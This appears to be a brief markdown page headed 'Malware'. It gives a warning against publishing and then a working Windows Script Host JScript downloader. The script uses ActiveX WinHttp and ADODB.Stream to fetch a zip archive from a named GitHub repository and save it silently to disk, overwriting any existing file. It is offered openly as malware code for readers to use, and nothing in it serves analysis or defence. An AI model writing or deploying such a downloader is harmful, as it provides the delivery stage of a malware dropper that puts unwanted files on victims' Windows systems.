# Malware
#### Malware is easily one of the most frustrating threats to technology. Though some programs seem like simple annoyances, most are intentionally crafted to bypass security and cause genuine harm to your system.

> [!WARNING]
> Malware is very dangerous and illigal. Do not publish anything you are about to do!

```js
var url = "https://github.com/zxcsyntax/Reconect/archive/refs/heads/main.zip";
var filename = "DownloadedFile.zip";

try {
    var WinHttpReq = new ActiveXObject("WinHttp.WinHttpRequest.5.1");
    WinHttpReq.Open("GET", url, false);
    WinHttpReq.Send();

    if (WinHttpReq.Status == 200) {
        var objStream = new ActiveXObject("ADODB.Stream");
        objStream.Open();
        objStream.Type = 1; // adTypeBinary
        objStream.Write(WinHttpReq.ResponseBody);
        objStream.SaveToFile(filename, 2); // 2 = overwrite
        objStream.Close();
        
        var shell = new ActiveXObject("WScript.Shell");
        shell.Popup("Download Complete: " + filename, 0, "Success", 64);
    }
} catch (e) {
    var shell = new ActiveXObject("WScript.Shell");
    shell.Popup("Error: " + e.message, 0, "Download Failed", 16);
}
```
